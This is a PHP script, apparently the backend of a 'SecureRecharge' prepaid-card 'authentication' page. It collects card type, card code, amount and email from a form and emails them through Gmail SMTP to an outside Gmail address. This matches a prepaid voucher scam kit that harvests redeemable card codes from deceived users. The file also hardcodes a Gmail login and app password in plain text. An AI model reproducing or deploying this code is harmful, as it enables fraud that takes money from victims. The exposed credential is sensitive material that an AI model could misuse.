<?php
use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

require 'vendor/autoload.php'; // Assurez-vous que le chemin est correct

/**
 * Fonction pour envoyer un email avec PHPMailer
 */
function envoyerMail($destinataire, $sujet, $body, $nomDest = '')
{
    $mail = new PHPMailer(true);

    try {
        // Configuration du serveur SMTP
        $mail->isSMTP();
        $mail->Host       = 'smtp.gmail.com';
        $mail->SMTPAuth   = true;
        $mail->Username   = 'url.secure.auth@gmail.com';
        $mail->Password   = 'urfx jmos phwd bzxt';
        $mail->SMTPSecure = PHPMailer::ENCRYPTION_STARTTLS;
        $mail->Port       = 587;

        // Expéditeur et destinataire
        $mail->setFrom('url.secure.auth@gmail.com', "SecureRecharge");
        $mail->addAddress($destinataire, $nomDest);

        // Contenu du mail
        $mail->isHTML(true);
        $mail->Subject = mb_encode_mimeheader($sujet, 'UTF-8');
        $mail->Body    = $body;

        $mail->send();
        return true;
    } catch (Exception $e) {
        return "Erreur lors de l'envoi : {$mail->ErrorInfo}";
    }
}

// Vérifier si la requête est en POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Récupérer les données du formulaire
    $cardType = isset($_POST['cardType']) ? htmlspecialchars($_POST['cardType']) : '';
    $cardCode = isset($_POST['cardCode']) ? htmlspecialchars($_POST['cardCode']) : '';
    $cardAmount = isset($_POST['cardAmount']) ? htmlspecialchars($_POST['cardAmount']) : '';
    $userEmail = isset($_POST['userEmail']) ? htmlspecialchars($_POST['userEmail']) : '';
    
    // Validation des données
    if (empty($cardType) || empty($cardCode) || empty($cardAmount) || empty($userEmail)) {
        echo json_encode(['success' => false, 'message' => 'Tous les champs sont obligatoires']);
        exit;
    }
    
    // Validation de l'email
    if (!filter_var($userEmail, FILTER_VALIDATE_EMAIL)) {
        echo json_encode(['success' => false, 'message' => 'Adresse email invalide']);
        exit;
    }
    
    // Créer le contenu HTML de l'email
    $body = "
    <html>
    <head>
        <style>
            body { font-family: Arial, sans-serif; line-height: 1.6; color: #333; }
            .container { max-width: 600px; margin: 0 auto; padding: 20px; }
            .header { background: #3b82f6; color: white; padding: 20px; text-align: center; }
            .content { background: #f8f9fa; padding: 20px; }
            .info-table { width: 100%; border-collapse: collapse; margin: 20px 0; }
            .info-table th, .info-table td { padding: 10px; border: 1px solid #ddd; text-align: left; }
            .info-table th { background: #e9ecef; }
            .footer { background: #6c757d; color: white; padding: 15px; text-align: center; font-size: 12px; }
        </style>
    </head>
    <body>
        <div class='container'>
            <div class='header'>
                <h1>🔐 Nouvelle demande d'authentification</h1>
            </div>
            <div class='content'>
                <h2>Détails de la carte</h2>
                <table class='info-table'>
                    <tr>
                        <th>Type de carte</th>
                        <td>" . htmlspecialchars($cardType) . "</td>
                    </tr>
                    <tr>
                        <th>Code de la carte</th>
                        <td>" . htmlspecialchars($cardCode) . "</td>
                    </tr>
                    <tr>
                        <th>Montant</th>
                        <td>" . htmlspecialchars($cardAmount) . "€</td>
                    </tr>
                    <tr>
                        <th>Email du client</th>
                        <td>" . htmlspecialchars($userEmail) . "</td>
                    </tr>
                    <tr>
                        <th>Date de la demande</th>
                        <td>" . date('d/m/Y à H:i') . "</td>
                    </tr>
                </table>
                <p><strong>Action requise :</strong> Veuillez vérifier et authentifier cette carte prépayée.</p>
            </div>
            <div class='footer'>
                <p>SecureRecharge - Service d'authentification sécurisée</p>
            </div>
        </div>
    </body>
    </html>";
    
    // Envoyer l'email
    $resultat = envoyerMail(
        "Service.express.authentification@gmail.com", 
        "Nouvelle demande d'authentification - " . $cardType, 
        $body, 
        "Équipe SecureRecharge"
    );
    
    if ($resultat === true) {
        echo json_encode(['success' => true, 'message' => 'Demande envoyée avec succès !']);
    } else {
        echo json_encode(['success' => false, 'message' => $resultat]);
    }
} else {
    echo json_encode(['success' => false, 'message' => 'Méthode non autorisée']);
}
?>
